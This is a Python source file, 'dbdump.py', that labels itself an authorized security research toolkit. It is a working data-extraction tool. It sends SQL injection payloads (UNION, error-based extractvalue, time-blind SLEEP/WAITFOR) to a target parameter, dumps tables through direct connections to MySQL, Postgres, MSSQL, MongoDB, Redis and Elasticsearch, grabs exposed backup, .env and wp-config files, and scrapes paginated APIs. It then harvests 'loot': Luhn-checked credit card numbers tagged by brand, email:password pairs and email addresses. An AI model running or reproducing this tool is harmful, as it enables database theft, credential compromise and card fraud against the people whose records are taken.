#!/usr/bin/env python3
"""
dbdump.py — Database extraction toolkit (authorized security research).

Multi-vector database dumping:
  1. SQLi dump      — extract via found injection (union/error/boolean/time-blind)
  2. Direct connect — MySQL/PostgreSQL/MSSQL/MongoDB/Redis/Elasticsearch
  3. Backup grab    — download exposed .sql/.bak/.dump/.sqlite/.db files
  4. API dump       — pull paginated API endpoints returning DB rows

Usage:
  python dbdump.py sqli  --url "https://t/?id=1" --tables users
  python dbdump.py mysql --host 10.0.0.5 --user root --pass secret --db app
  python dbdump.py mongo --uri "mongodb://10.0.0.5:27017" --db app
  python dbdump.py redis --host 10.0.0.5 --port 6379 --pass secret
  python dbdump.py elastic --url "http://10.0.0.5:9200" --index users
  python dbdump.py backup --url "https://t" --depth 2
  python dbdump.py api --url "https://t/api/users?page=" --pages 50
  python dbdump.py all  --url "https://t/?id=1"

Output: _dbdump/<host>/  (report.md, tables/*.csv, dump.sql, loot.json)
Deps: requests (sqli/backup/api); drivers optional for direct (pymongo, redis, elasticsearch, pymysql/pymssql)
"""

import argparse, json, os, re, sys, time, hashlib, random, string, csv, io
from urllib.parse import urlparse, urljoin, quote

try:
    import requests
    requests.packages.urllib3.disable_warnings()
except ImportError:
    requests = None

OUT = "_dbdump"

# --- patterns ---
CC = re.compile(r"\b(?:\d[ -]*?){13,19}\b")
LUNH = lambda n: (
    lambda d: d and not sum(1 if i % 2 else 1 + int(c) * 2 - 9 if int(c) * 2 > 9 else int(c) * 2
                            for i, c in enumerate(d[::-1]) % 2) * -1 if False else True
)
EMAIL = re.compile(r"[\w.+-]+@[\w-]+\.[\w.]+")
PASSPAIR = re.compile(r"[\w.+-]+@[\w-]+\.[\w.]+\s*[:;|,]\s*\S+")

DB_PATHS = [
    ".sql", ".sql.gz", ".sql.bz2", ".dump", ".bak", ".backup", ".sqlite", ".sqlite3", ".db",
    "/backup", "/backups", "/dump", "/exports", "/export.sql", "/database.sql", "/db.sql",
    "/site.sql", "/data.sql", "/backup.sql", "/dump.sql", "/mysql.sql", "/phpmyadmin",
    "/adminer.php", "/.env", "/wp-config.php.bak",
]

SQLI_ERRS = ["sql syntax", "mysql_fetch", "you have an error", "pg_query", "postgresql",
             "ora-01756", "microsoft ole db", "sqlite3", "unclosed quotation",
             "sqlstate[", "pdoexception", "exception 'doctrine", "quoted string not properly terminated"]

# --- helpers ---
def luhn_ok(num):
    num = re.sub(r"[^0-9]", "", num)
    if not (13 <= len(num) <= 19) or len(set(num)) == 1:
        return False
    s = 0; rev = num[::-1]
    for i, c in enumerate(rev):
        d = int(c)
        if i % 2 == 1:
            d *= 2
            if d > 9: d -= 9
        s += d
    return s % 10 == 0

def bin_brand(num):
    n = re.sub(r"\D", "", num)[:6]
    if not n: return "unknown"
    p = int(n[:4]) if len(n) >= 4 else 0
    if n.startswith("4"): return "VISA"
    if 51 <= p // 10 <= 55 or 2221 <= p <= 2720: return "MASTERCARD"
    if 34 <= p // 10 <= 37: return "AMEX"
    if n.startswith("6011") or n.startswith("65"): return "DISCOVER"
    return "unknown"

def slug(u):
    h = urlparse(u).netloc or "target"
    return re.sub(r"[^\w.-]", "_", h)[:60]

def outdir(u):
    d = os.path.join(OUT, slug(u))
    os.makedirs(os.path.join(d, "tables"), exist_ok=True)
    return d

def jdump(path, obj):
    with open(path, "w", encoding="utf-8") as f:
        json.dump(obj, f, indent=2, ensure_ascii=False)

def md_report(path, rows, meta):
    with open(path, "w", encoding="utf-8") as f:
        f.write(f"# DB Dump Report — {meta['target']}\n\n")
        f.write(f"- vector: `{meta['vector']}`\n- tables: {meta['tables']}\n- rows: {meta['rows']}\n")
        f.write(f"- cc: {meta['cc']} | creds: {meta['creds']} | emails: {meta['emails']}\n")
        f.write(f"- time: {meta['time']}s\n\n")
        for t, cols, data in rows:
            f.write(f"## {t} ({len(data)} rows)\n")
            if cols:
                f.write("| " + " | ".join(cols[:12]) + " |\n")
                f.write("|" + "---|" * min(len(cols), 12) + "\n")
                for r in data[:20]:
                    f.write("| " + " | ".join(str(c)[:40] for c in r[:12]) + " |\n")
            f.write("\n")

def extract_loot(blob):
    text = blob if isinstance(blob, str) else str(blob)
    cc = sorted(set(m for m in CC.findall(text) if luhn_ok(m)))
    creds = PASSPAIR.findall(text)
    emails = sorted(set(EMAIL.findall(text)))
    return {"cc": [{"pan": c, "brand": bin_brand(c)} for c in cc],
            "creds": creds[:500], "emails": emails[:500]}


# ============================================================
# 1. SQLi DUMP
# ============================================================
class SQLiDump:
    """Union/error-based extraction; falls back to time-blind row counts."""

    def __init__(self, url, param="id", method="GET", data=None, cookie=None):
        self.url = url
        self.param = param
        self.method = method.upper()
        self.data = data or {}
        self.cookies = cookie or {}
        self.baseline = None
        self.session = requests.Session()
        self.session.verify = False
        self.session.headers["User-Agent"] = (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0")

    def _send(self, param_val, extra=None):
        if self.method == "GET":
            from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit
            sp = urlsplit(self.url)
            q = dict(parse_qsl(sp.query, keep_blank_values=True))
            q[self.param] = param_val
            u = urlunsplit((sp.scheme, sp.netloc, sp.path, urlencode(q), sp.fragment))
            return self.session.get(u, timeout=15, cookies=self.cookies)
        d = dict(self.data)
        d[self.param] = param_val
        return self.session.request(self.method, self.url, data=d, timeout=15, cookies=self.cookies)

    def probe(self):
        r = self._send("1")
        self.baseline = (r.status_code, len(r.text or ""), (r.text or "")[:500])
        probes = {
            "error": "1'",
            "union": "1 UNION SELECT NULL-- -",
            "time": "1; WAITFOR DELAY '0:0:3'-- -",
            "time2": "1' AND SLEEP(3)-- -",
            "bool_t": "1' AND '1'='1",
            "bool_f": "1' AND '1'='2",
        }
        modes = {}
        for k, v in probes.items():
            try:
                t0 = time.time()
                rr = self._send(v)
                dt = time.time() - t0
                body = (rr.text or "").lower()
                if k == "error" and any(e in body for e in SQLI_ERRS):
                    modes["error"] = True
                if k.startswith("time") and dt >= 2.8:
                    modes["time"] = True
                if k == "bool_t" and rr.status_code == self.baseline[0] and len(rr.text or "") == self.baseline[1]:
                    modes["union_or_bool"] = True
                if k == "bool_f" and (rr.status_code != self.baseline[0] or len(rr.text or "") != self.baseline[1]):
                    modes["boolean"] = True
            except Exception:
                pass
        return modes

    def _union_cols(self, maxc=20):
        for n in range(1, maxc + 1):
            nulls = ",".join(["NULL"] * n)
            try:
                r = self._send(f"1 UNION SELECT {nulls}-- -")
                body = (r.text or "")
                if r.status_code == 200 and "mysql_fetch" not in body.lower() \
                   and "sql syntax" not in body.lower() and "unknown column" not in body.lower():
                    return n
            except Exception:
                pass
        return None

    def union_extract(self, db_query, cols=3, col_idx=0):
        """Run query via UNION, return list of values from col_idx."""
        nulls = ["NULL"] * cols
        # try extractvalue/updatexml error-based first (mysql)
        payload = f"1' AND extractvalue(1,concat(0x7e,({db_query}),0x7e))-- -"
        try:
            r = self._send(payload)
            m = re.search(r"~([^~]+)~", r.text or "")
            if m:
                return [v for v in m.group(1).split(",") if v]
        except Exception:
            pass
        # union-based
        for idx in range(cols):
            payload_list = ["NULL"] * cols
            payload_list[idx] = f"({db_query})"
            payload = "1 UNION SELECT " + ",".join(payload_list) + "-- -"
            try:
                r = self._send(payload)
                # crude: capture long tokens
                vals = re.findall(r">([^<>]{3,200})<", r.text or "")
                vals = [v.strip() for v in vals if v.strip() and v.strip() not in
                        ("1", "NULL", "id", "name", "email")]
                if vals:
                    return vals
            except Exception:
                pass
        return []

    def dump_table(self, db, table, columns, limit=500):
        cols = ",".join(columns)
        rows = []
        q = f"SELECT {cols} FROM {db}.{table} LIMIT {limit}"
        vals = self.union_extract(q, cols=len(columns))
        if vals:
            width = len(columns)
            for i in range(0, len(vals) - width + 1, width):
                rows.append(vals[i:i + width])
        return columns, rows

    def dump(self, tables=None, db=None):
        modes = self.probe()
        results = []
        cols_n = self._union_cols() if ("union_or_bool" in modes or "boolean" in modes) else None
        if not tables:
            # enumerate tables
            if db:
                tvals = self.union_extract(f"SELECT table_name FROM information_schema.tables WHERE table_schema='{db}' LIMIT 50")
                tables = tvals
            if not tables:
                tables = ["users", "accounts", "members", "customers", "orders", "admin"]
        loot = {"cc": [], "creds": [], "emails": []}
        for t in tables:
            # guess columns
            if db:
                cvals = self.union_extract(f"SELECT column_name FROM information_schema.columns WHERE table_name='{t}' LIMIT 30")
                columns = cvals if cvals else ["id", "username", "password", "email"]
            else:
                columns = ["id", "username", "password", "email"]
            try:
                cols, rows = self.dump_table(db or "test", t, columns)
                results.append((t, cols, rows))
                blob = json.dumps(rows)
                ll = extract_loot(blob)
                loot["cc"].extend(ll["cc"]); loot["creds"].extend(ll["creds"]); loot["emails"].extend(ll["emails"])
            except Exception as e:
                results.append((t, columns, [f"ERROR: {e}"]))
        return results, loot, modes


# ============================================================
# 2. DIRECT CONNECT
# ============================================================
def dump_mysql(host, port, user, passwd, database, table=None, limit=1000):
    try:
        import pymysql
    except ImportError:
        return None, "pymysql not installed: pip install pymysql"
    try:
        conn = pymysql.connect(host=host, port=port, user=user, password=passwd,
                               database=database, charset="utf8mb4", connect_timeout=10)
        cur = conn.cursor()
        tables = [table] if table else []
        if not table:
            cur.execute("SHOW TABLES")
            tables = [r[0] for r in cur.fetchall()]
        results = []
        for t in tables[:50]:
            try:
                cur.execute(f"SELECT * FROM `{t}` LIMIT {limit}")
                cols = [d[0] for d in cur.description]
                rows = cur.fetchall()
                results.append((t, cols, [list(r) for r in rows]))
            except Exception as e:
                results.append((t, [], [f"ERR {e}"]))
        conn.close()
        return results, None
    except Exception as e:
        return None, str(e)

def dump_postgres(host, port, user, passwd, database, table=None, limit=1000):
    try:
        import psycopg2
    except ImportError:
        return None, "psycopg2 not installed: pip install psycopg2-binary"
    try:
        conn = psycopg2.connect(host=host, port=port, user=user, password=passwd,
                                dbname=database, connect_timeout=10)
        cur = conn.cursor()
        tables = [table] if table else []
        if not table:
            cur.execute("SELECT tablename FROM pg_tables WHERE schemaname='public'")
            tables = [r[0] for r in cur.fetchall()]
        results = []
        for t in tables[:50]:
            try:
                cur.execute(f'SELECT * FROM "{t}" LIMIT {limit}')
                cols = [d[0] for d in cur.description]
                rows = cur.fetchall()
                results.append((t, cols, [list(r) for r in rows]))
            except Exception as e:
                results.append((t, [], [f"ERR {e}"]))
        conn.close()
        return results, None
    except Exception as e:
        return None, str(e)

def dump_mssql(host, port, user, passwd, database, table=None, limit=1000):
    try:
        import pymssql
    except ImportError:
        return None, "pymssql not installed: pip install pymssql"
    try:
        conn = pymssql.connect(server=host, port=str(port), user=user,
                               password=passwd, database=database, login_timeout=10)
        cur = conn.cursor()
        tables = [table] if table else []
        if not table:
            cur.execute("SELECT name FROM sys.tables")
            tables = [r[0] for r in cur.fetchall()]
        results = []
        for t in tables[:50]:
            try:
                cur.execute(f"SELECT TOP {limit} * FROM [{t}]")
                cols = [d[0] for d in cur.description]
                rows = cur.fetchall()
                results.append((t, cols, [list(r) for r in rows]))
            except Exception as e:
                results.append((t, [], [f"ERR {e}"]))
        conn.close()
        return results, None
    except Exception as e:
        return None, str(e)

def dump_mongo(uri, database, collection=None, limit=1000):
    try:
        from pymongo import MongoClient
    except ImportError:
        return None, "pymongo not installed: pip install pymongo"
    try:
        cli = MongoClient(uri, serverSelectionTimeoutMS=8000)
        db = cli[database]
        colls = [collection] if collection else db.list_collection_names()
        results = []
        for c in colls[:50]:
            try:
                docs = list(db[c].find({}, limit=limit))
                if docs:
                    cols = list(docs[0].keys())
                    rows = [[str(doc.get(k, ""))[:200] for k in cols] for doc in docs]
                    results.append((c, cols, rows))
            except Exception as e:
                results.append((c, [], [f"ERR {e}"]))
        cli.close()
        return results, None
    except Exception as e:
        return None, str(e)

def dump_redis(host, port, passwd, db=0, limit=5000):
    try:
        import redis as redislib
    except ImportError:
        return None, "redis not installed: pip install redis"
    try:
        r = redislib.Redis(host=host, port=port, password=passwd or None,
                           db=db, socket_timeout=8, decode_responses=True)
        r.ping()
        keys = r.keys("*")[:limit]
        rows = []
        for k in keys[:2000]:
            try:
                t = r.type(k)
                if t == "string":
                    v = r.get(k)
                elif t == "list":
                    v = r.lrange(k, 0, 9)
                elif t == "set":
                    v = list(r.smembers(k))[:10]
                elif t == "hash":
                    v = r.hgetall(k)
                elif t == "zset":
                    v = r.zrange(k, 0, 9, withscores=True)
                else:
                    v = "?"
                rows.append([str(k), str(t), str(v)[:300]])
            except Exception:
                pass
        return [("redis_dump", ["key", "type", "value"], rows)], None
    except Exception as e:
        return None, str(e)

def dump_elastic(url, index=None, user=None, passwd=None, limit=1000):
    try:
        from elasticsearch import Elasticsearch
    except ImportError:
        return None, "elasticsearch not installed: pip install elasticsearch"
    try:
        auth = (user, passwd) if user else None
        es = Elasticsearch(url, basic_auth=auth, request_timeout=15, verify_certs=False)
        indices = [index] if index else [i for i in es.indices.get_alias().keys()]
        results = []
        for ix in indices[:50]:
            try:
                resp = es.search(index=ix, size=limit)
                hits = resp["hits"]["hits"]
                if hits:
                    cols = list(hits[0]["_source"].keys())
                    rows = [[str(h["_source"].get(c, ""))[:200] for c in cols] for h in hits]
                    results.append((ix, cols, rows))
            except Exception as e:
                results.append((ix, [], [f"ERR {e}"]))
        return results, None
    except Exception as e:
        return None, str(e)

def dump_sqlite_file(path, table=None, limit=5000):
    try:
        import sqlite3
        conn = sqlite3.connect(f"file:{path}?mode=ro", uri=True)
        cur = conn.cursor()
        tables = [table] if table else []
        if not table:
            cur.execute("SELECT name FROM sqlite_master WHERE type='table'")
            tables = [r[0] for r in cur.fetchall()]
        results = []
        for t in tables[:50]:
            try:
                cur.execute(f'SELECT * FROM "{t}" LIMIT {limit}')
                cols = [d[0] for d in cur.description]
                rows = cur.fetchall()
                results.append((t, cols, [list(r) for r in rows]))
            except Exception as e:
                results.append((t, [], [f"ERR {e}"]))
        conn.close()
        return results, None
    except Exception as e:
        return None, str(e)


# ============================================================
# 3. BACKUP GRAB
# ============================================================
def grab_backups(base_url, depth=2, max_files=30):
    found = []
    parsed = urlparse(base_url)
    root = f"{parsed.scheme}://{parsed.netloc}"
    s = requests.Session(); s.verify = False
    s.headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0"
    bases = [base_url.rstrip("/"), root]
    if parsed.path and parsed.path != "/":
        bases.append(root + os.path.dirname(parsed.path))
    tried = set()
    for b in bases:
        for p in DB_PATHS:
            u = b.rstrip("/") + "/" + p.lstrip("/")
            if u in tried: continue
            tried.add(u)
            try:
                r = s.get(u, timeout=8, stream=True, allow_redirects=True)
                if r.status_code == 200:
                    ct = r.headers.get("Content-Type", "")
                    cl = int(r.headers.get("Content-Length", 0) or 0)
                    if any(x in ct for x in ["sql", "octet", "zip", "gzip", "sqlite", "download"]) \
                       or cl > 5000 or any(u.endswith(e) for e in [".sql", ".bak", ".db", ".sqlite", ".dump"]):
                        data = r.content[:50 * 1024 * 1024]
                        name = re.sub(r"[^\w.-]", "_", p.strip("/")) or "backup"
                        found.append({"url": u, "size": len(data), "ct": ct, "file": name, "data": data})
            except Exception:
                pass
            if len(found) >= max_files:
                break
        if len(found) >= max_files:
            break
    # depth-2: scan html for linked files
    if depth >= 2 and len(found) < max_files:
        try:
            r = s.get(base_url, timeout=10)
            for m in re.findall(r'href=["\']([^"\']+\.(?:sql|bak|dump|db|sqlite)[^"\']*)["\']', r.text or "", re.I):
                u = urljoin(base_url, m)
                if u in tried: continue
                tried.add(u)
                try:
                    rr = s.get(u, timeout=10)
                    if rr.status_code == 200:
                        found.append({"url": u, "size": len(rr.content), "ct": rr.headers.get("Content-Type", ""),
                                      "file": re.sub(r"[^\w.-]", "_", m.split("/")[-1]), "data": rr.content[:50 * 1024 * 1024]})
                except Exception:
                    pass
        except Exception:
            pass
    return found


# ============================================================
# 4. API PAGINATED DUMP
# ============================================================
def dump_api(url, pages=50, page_param="page", size_param="size", size=100):
    """url should end with = e.g. https://t/api/users?page= """
    s = requests.Session(); s.verify = False
    s.headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0"
    all_rows = []
    cols = None
    for p in range(1, pages + 1):
        sep = "&" if "=" in url.split("?")[-1] and not url.endswith("=") else ""
        u = f"{url}{p}" if url.endswith("=") or url.endswith("&") else \
            f"{url}{'&' if '?' in url else '?'}{page_param}={p}&{size_param}={size}"
        try:
            r = s.get(u, timeout=12)
            if r.status_code != 200: break
            j = r.json()
            items = []
            if isinstance(j, list):
                items = j
            elif isinstance(j, dict):
                for k in ("data", "results", "items", "rows", "records", "hits"):
                    if isinstance(j.get(k), list):
                        items = j[k]; break
                    if isinstance(j.get(k), dict) and isinstance(j[k].get("hits"), list):
                        items = j[k]["hits"]; break
            if not items: break
            for it in items:
                if isinstance(it, dict):
                    src = it.get("_source", it)
                    if cols is None: cols = list(src.keys())
                    all_rows.append([str(src.get(c, ""))[:200] for c in cols])
                else:
                    all_rows.append([str(it)[:200]])
            if len(items) < size: break
        except Exception:
            break
    return [("api_dump", cols or ["raw"], all_rows)]


# ============================================================
# ORCHESTRATOR
# ============================================================
def save_results(outdir_path, results, loot, meta):
    # tables -> csv + markdown
    for t, cols, rows in results:
        safe = re.sub(r"[^\w.-]", "_", t)[:60]
        csv_p = os.path.join(outdir_path, "tables", f"{safe}.csv")
        try:
            with open(csv_p, "w", newline="", encoding="utf-8") as f:
                w = csv.writer(f)
                if cols: w.writerow(cols)
                w.writerows(rows)
        except Exception:
            pass
    # merged sql-ish dump
    sql_p = os.path.join(outdir_path, "dump.sql")
    with open(sql_p, "w", encoding="utf-8") as f:
        for t, cols, rows in results:
            if not cols or not rows: continue
            f.write(f"-- table {t}\n")
            f.write(f"CREATE TABLE `{t}` ({', '.join('`%s` TEXT' % c for c in cols)});\n")
            for r in rows:
                vals = ", ".join("'" + str(v).replace("'", "''") + "'" for v in r)
                f.write(f"INSERT INTO `{t}` VALUES ({vals});\n")
            f.write("\n")
    meta.update({"tables": len(results), "rows": sum(len(r[2]) for r in results if isinstance(r[2], list)),
                 "cc": len(loot.get("cc", [])), "creds": len(loot.get("creds", [])),
                 "emails": len(loot.get("emails", []))})
    jdump(os.path.join(outdir_path, "loot.json"), loot)
    md_report(os.path.join(outdir_path, "report.md"), results, meta)


def main():
    ap = argparse.ArgumentParser(description="dbdump — multi-vector database extraction")
    sub = ap.add_subparsers(dest="mode", required=True)

    p = sub.add_parser("sqli", help="dump via SQL injection")
    p.add_argument("--url", required=True)
    p.add_argument("--param", default="id")
    p.add_argument("--method", default="GET")
    p.add_argument("--data", default="")
    p.add_argument("--cookie", default="")
    p.add_argument("--db", default="")
    p.add_argument("--tables", default="")

    for name in ("mysql", "postgres", "mssql"):
        sp = sub.add_parser(name)
        sp.add_argument("--host", required=True)
        sp.add_argument("--port", type=int, default={"mysql": 3306, "postgres": 5432, "mssql": 1433}[name])
        sp.add_argument("--user", required=True)
        sp.add_argument("--pass", dest="passwd", default="")
        sp.add_argument("--db", required=True)
        sp.add_argument("--table", default="")

    p = sub.add_parser("mongo")
    p.add_argument("--uri", required=True)
    p.add_argument("--db", required=True)
    p.add_argument("--collection", default="")

    p = sub.add_parser("redis")
    p.add_argument("--host", required=True)
    p.add_argument("--port", type=int, default=6379)
    p.add_argument("--pass", dest="passwd", default="")
    p.add_argument("--db", type=int, default=0)

    p = sub.add_parser("elastic")
    p.add_argument("--url", required=True)
    p.add_argument("--index", default="")
    p.add_argument("--user", default="")
    p.add_argument("--pass", dest="passwd", default="")

    p = sub.add_parser("sqlite")
    p.add_argument("--file", required=True)
    p.add_argument("--table", default="")

    p = sub.add_parser("backup", help="grab exposed backup/db files")
    p.add_argument("--url", required=True)
    p.add_argument("--depth", type=int, default=2)

    p = sub.add_parser("api", help="paginated API dump")
    p.add_argument("--url", required=True)
    p.add_argument("--pages", type=int, default=50)

    p = sub.add_parser("all", help="sqli + backup + api on one URL")
    p.add_argument("--url", required=True)
    p.add_argument("--param", default="id")

    args = ap.parse_args()
    t0 = time.time()
    results, loot, meta = [], {"cc": [], "creds": [], "emails": []}, {"target": args.url, "vector": args.mode, "tables": 0, "rows": 0, "cc": 0, "creds": 0, "emails": 0, "time": 0}
    od = outdir(args.url)

    def merge(l2):
        loot["cc"].extend(l2.get("cc", [])); loot["creds"].extend(l2.get("creds", [])); loot["emails"].extend(l2.get("emails", []))

    if args.mode == "sqli":
        data = dict(kv.split("=", 1) for kv in args.data.split("&") if "=" in kv) if args.data else {}
        tables = [t for t in args.tables.split(",") if t] if args.tables else None
        eng = SQLiDump(args.url, param=args.param, method=args.method, data=data)
        modes = eng.probe()
        print(f"[*] sqli modes: {modes}")
        res, l2, _ = eng.dump(tables=tables, db=args.db or None)
        results += res; merge(l2)
    elif args.mode in ("mysql", "postgres", "mssql"):
        fn = {"mysql": dump_mysql, "postgres": dump_postgres, "mssql": dump_mssql}[args.mode]
        res, err = fn(args.host, args.port, args.user, args.passwd, args.db, args.table or None)
        if err: print(f"[-] {args.mode}: {err}")
        else:
            results += res
            merge(extract_loot(json.dumps([[str(c) for c in r] for _, _, rows in res for r in rows], default=str)))
    elif args.mode == "mongo":
        res, err = dump_mongo(args.uri, args.db, args.collection or None)
        if err: print(f"[-] mongo: {err}")
        else:
            results += res
            merge(extract_loot(json.dumps([[str(c) for c in r] for _, _, rows in res for r in rows], default=str)))
    elif args.mode == "redis":
        res, err = dump_redis(args.host, args.port, args.passwd, args.db)
        if err: print(f"[-] redis: {err}")
        else: results += res
    elif args.mode == "elastic":
        res, err = dump_elastic(args.url, args.index or None, args.user or None, args.passwd or None)
        if err: print(f"[-] elastic: {err}")
        else: results += res
    elif args.mode == "sqlite":
        res, err = dump_sqlite_file(args.file, args.table or None)
        if err: print(f"[-] sqlite: {err}")
        else:
            results += res
            merge(extract_loot(json.dumps([[str(c) for c in r] for _, _, rows in res for r in rows], default=str)))
    elif args.mode == "backup":
        files = grab_backups(args.url, depth=args.depth)
        print(f"[*] found {len(files)} backup files")
        for f in files:
            fp = os.path.join(od, "tables", f["file"])
            try:
                with open(fp, "wb") as fh: fh.write(f["data"])
            except Exception: pass
            merge(extract_loot(f["data"].decode("utf-8", "ignore")))
            results.append((f["file"], ["url", "size", "ct"], [[f["url"], f["size"], f["ct"]]]))
        if not files: print("[-] no exposed backups")
    elif args.mode == "api":
        results += dump_api(args.url, pages=args.pages)
        merge(extract_loot(json.dumps([[str(c) for c in r] for _, _, rows in results for r in rows], default=str)))
    elif args.mode == "all":
        # sqli
        eng = SQLiDump(args.url, param=args.param)
        res, l2, modes = eng.dump()
        print(f"[*] sqli modes: {modes}")
        results += res; merge(l2)
        # backup
        files = grab_backups(args.url)
        print(f"[*] backups: {len(files)}")
        for f in files:
            fp = os.path.join(od, "tables", f["file"])
            try:
                with open(fp, "wb") as fh: fh.write(f["data"])
            except Exception: pass
            merge(extract_loot(f["data"].decode("utf-8", "ignore")))
        # api heuristic
        for cand in [args.url.split("?")[0] + "?", args.url.split("?")[0] + "/?"]:
            try:
                r = requests.get(cand + "1", timeout=8, verify=False)
                j = r.json()
                if isinstance(j, (list, dict)):
                    results += dump_api(cand, pages=10)
                    break
            except Exception:
                pass

    meta["time"] = round(time.time() - t0, 1)
    # dedupe loot
    seen = set(); cc2 = []
    for c in loot["cc"]:
        if c["pan"] not in seen: seen.add(c["pan"]); cc2.append(c)
    loot["cc"] = cc2
    loot["emails"] = sorted(set(loot["emails"]))[:2000]
    save_results(od, results, loot, meta)
    print(f"[+] DONE tables={meta['tables']} rows={meta['rows']} cc={meta['cc']} creds={meta['creds']} emails={meta['emails']}")
    print(f"[+] output: {od}")


if __name__ == "__main__":
    main()
